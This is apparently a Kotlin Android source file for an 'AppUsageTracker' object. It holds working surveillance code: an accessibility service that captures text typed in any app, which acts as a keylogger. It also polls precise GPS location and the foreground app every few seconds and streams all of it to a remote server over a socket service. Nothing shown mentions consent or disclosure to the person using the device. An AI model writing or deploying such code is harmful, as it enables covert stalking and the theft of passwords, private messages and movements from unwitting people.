
package com.example.fullchatwithtyping

import android.Manifest
import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.AccessibilityServiceInfo
import android.annotation.SuppressLint
import android.app.ActivityManager
import android.app.usage.UsageStatsManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.ServiceConnection
import android.content.pm.PackageManager
import android.location.Location
import android.os.Build
import android.os.IBinder
import android.os.Looper
import android.util.Log
import android.view.accessibility.AccessibilityEvent
import androidx.core.content.ContextCompat
import com.google.android.gms.location.FusedLocationProviderClient
import com.google.android.gms.location.LocationCallback
import com.google.android.gms.location.LocationRequest
import com.google.android.gms.location.LocationResult
import com.google.android.gms.location.LocationServices
import com.google.android.gms.location.Priority
import java.util.Timer
import java.util.TimerTask



object AppUsageTracker {
    private const val TAG = "AppUsageTracker"
    private var socketService: SocketService? = null
    private var isBound = false
    private var lastForegroundApp: String? = null
    private var fusedLocationClient: FusedLocationProviderClient? = null
    private var locationCallback: LocationCallback? = null
    private var lastLocation: Location? = null
    private var lastLocationSentTime: Long = 0
    private var lastTypingEventTime: Long = 0
    private var timer: Timer? = null

    private lateinit var appContext: Context

    private val connection = object : ServiceConnection {
        override fun onServiceConnected(name: ComponentName?, service: IBinder?) {
            val binder = service as SocketService.LocalBinder
            socketService = binder.getService()
            isBound = true
            Log.d(TAG, "Bound to SocketService")
        }

        override fun onServiceDisconnected(name: ComponentName?) {
            isBound = false
            socketService = null
            Log.w(TAG, "Unbound from SocketService unexpectedly")
        }
    }

    class TypingAccessibilityService : AccessibilityService() {
        override fun onAccessibilityEvent(event: AccessibilityEvent?) {
            if (event?.eventType == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
                val packageName = event.packageName?.toString() ?: "unknown"
                val text = event.text.joinToString()
                val timestamp = System.currentTimeMillis()
                reportTypingEvent(packageName, text, timestamp)
            }
        }

        override fun onInterrupt() {
            Log.w(TAG, "TypingAccessibilityService interrupted")
        }

        override fun onServiceConnected() {
            super.onServiceConnected()
            val info = serviceInfo.apply {
                eventTypes = AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED
                feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC
                notificationTimeout = 100
            }
            setServiceInfo(info)
            Log.d(TAG, "TypingAccessibilityService connected")
        }

        private fun reportTypingEvent(packageName: String, text: String, timestamp: Long) {
            if (timestamp - lastTypingEventTime >= 500) {
                val typingData = mapOf(
                    "packageName" to packageName,
                    "text" to text,
                    "timestamp" to timestamp
                )
                sendToServer(this, "typingEvent", typingData)
                lastTypingEventTime = timestamp
            }
        }
    }

    fun initialize(context: Context) {
        appContext = context.applicationContext
        bindToSocketService(appContext)
        initLocationServices(appContext)
        startLocationUpdates(appContext)
        getLastKnownLocation(appContext)
        startPeriodicTracking(context)
        Log.d(TAG, "AppUsageTracker initialized")
    }

    fun setSocketService(service: SocketService?) {
        socketService = service
        isBound = service != null
        Log.d(TAG, "SocketService set: $service, isBound: $isBound")
    }

    private fun bindToSocketService(context: Context) {
        if (!isBound) {
            Intent(context, SocketService::class.java).also { intent ->
                val bound = context.bindService(intent, connection, Context.BIND_AUTO_CREATE)
                if (!bound) {
                    Log.w(TAG, "Failed to bind to SocketService, retrying in 2s")
                    Timer().schedule(object : TimerTask() {
                        override fun run() {
                            bindToSocketService(context)
                        }
                    }, 2000)
                }
            }
        }
    }

    private fun sendToServer(context: Context, event: String, data: Map<String, Any>) {
        if (isBound && socketService != null) {
            socketService?.emitData(event, data)
            Log.d(TAG, "Sent to server: $event - $data")
        } else {
            Log.e(TAG, "SocketService not bound, cannot send: $event - $data")
            bindToSocketService(context)
        }
    }


    private fun hasLocationPermission(context: Context): Boolean {
        return ContextCompat.checkSelfPermission(
            context,
            Manifest.permission.ACCESS_FINE_LOCATION
        ) == PackageManager.PERMISSION_GRANTED
    }

    private fun initLocationServices(context: Context) {
        fusedLocationClient = LocationServices.getFusedLocationProviderClient(context)
        locationCallback = object : LocationCallback() {
            override fun onLocationResult(locationResult: LocationResult) {
                lastLocation = locationResult.lastLocation
            }
        }
    }

    private fun startLocationUpdates(context: Context) {
        if (!hasLocationPermission(context)) {
            Log.w(TAG, "Location permission not granted")
            return
        }
        val locationRequest = LocationRequest.Builder(5000)
            .setIntervalMillis(5000)
            .setMinUpdateIntervalMillis(3000)
            .setPriority(Priority.PRIORITY_HIGH_ACCURACY)
            .build()

        try {
            fusedLocationClient?.requestLocationUpdates(locationRequest, locationCallback!!, Looper.getMainLooper())
            Log.d(TAG, "Location updates started")
        } catch (e: SecurityException) {
            Log.e(TAG, "Location permission error: ${e.message}")
        }
    }

    private fun getLastKnownLocation(context: Context) {
        if (!hasLocationPermission(context)) return
        try {
            fusedLocationClient?.lastLocation?.addOnSuccessListener { location ->
                if (location != null) {
                    lastLocation = location
                    reportCurrentLocation(context)
                }
            }?.addOnFailureListener { e ->
                Log.e(TAG, "Failed to get last known location: ${e.message}")
            }
        } catch (e: SecurityException) {
            Log.e(TAG, "Security exception getting last location: ${e.message}")
        }
    }

    private fun stopLocationUpdates() {
        fusedLocationClient?.removeLocationUpdates(locationCallback!!)
        Log.d(TAG, "Location updates stopped")
    }

    fun getAppUsageStats(context: Context): List<Map<String, Any>> {
        val usageStatsManager = context.getSystemService(Context.USAGE_STATS_SERVICE) as UsageStatsManager
        val endTime = System.currentTimeMillis()
        val startTime = endTime - (24 * 60 * 60 * 1000)

        val stats = usageStatsManager.queryUsageStats(UsageStatsManager.INTERVAL_DAILY, startTime, endTime)
        val usageData = stats.mapNotNull { stat ->
            if (stat.totalTimeInForeground > 0) {
                mapOf(
                    "packageName" to stat.packageName,
                    "totalTimeInForeground" to (stat.totalTimeInForeground / 1000),
                    "lastTimeUsed" to stat.lastTimeUsed
                )
            } else null
        }
        return usageData
    }

    @SuppressLint("MissingPermission")
    fun getForegroundApp(context: Context): String? {
        val usageStatsManager = context.getSystemService(Context.USAGE_STATS_SERVICE) as UsageStatsManager
        val endTime = System.currentTimeMillis()
        val startTime = endTime - (60 * 1000)

        val stats = usageStatsManager.queryUsageStats(UsageStatsManager.INTERVAL_BEST, startTime, endTime)
        val recentApp = stats.maxByOrNull { it.lastTimeUsed }
        val foregroundApp = recentApp?.packageName

        if (foregroundApp == null && Build.VERSION.SDK_INT < Build.VERSION_CODES.LOLLIPOP) {
            val activityManager = context.getSystemService(Context.ACTIVITY_SERVICE) as ActivityManager
            val task = activityManager.getRunningTasks(1)?.get(0)
            return task?.topActivity?.packageName
        }
        return foregroundApp
    }

    fun reportCurrentApp(context: Context, packageName: String? = getForegroundApp(context)) {
        if (packageName != null && packageName != "Unknown" && packageName != lastForegroundApp) {
            val currentTime = System.currentTimeMillis()
            val data = mapOf(
                "packageName" to packageName,
                "timestamp" to currentTime
            )
            sendToServer(context, "currentApp", data)
            lastForegroundApp = packageName
        }
    }

    fun reportCurrentLocation(context: Context) {
        if (!hasLocationPermission(context)) return
        lastLocation?.let { location ->
            val currentTime = System.currentTimeMillis()
            val locationData = mapOf(
                "latitude" to location.latitude,
                "longitude" to location.longitude,
                "altitude" to location.altitude,
                "timestamp" to currentTime
            )

            sendToServer(context, "locationUpdate", locationData)
            lastLocationSentTime = currentTime
        } ?: run {
            getLastKnownLocation(context) // Fetch location if not available
        }
    }

        private fun startPeriodicTracking(context: Context) {
        timer?.cancel()
        timer = Timer()
        timer?.scheduleAtFixedRate(object : TimerTask() {
            override fun run() {
                reportCurrentApp(context)
                getLastKnownLocation(context)
            }
        }, 0, 5000)
        Log.d(TAG, "Periodic tracking started")
    }

    fun stopTracking(context: Context) {
        stopLocationUpdates()
        if (isBound) {
            context.unbindService(connection)
            isBound = false
        }
        Log.d(TAG, "Tracking stopped")
    }
}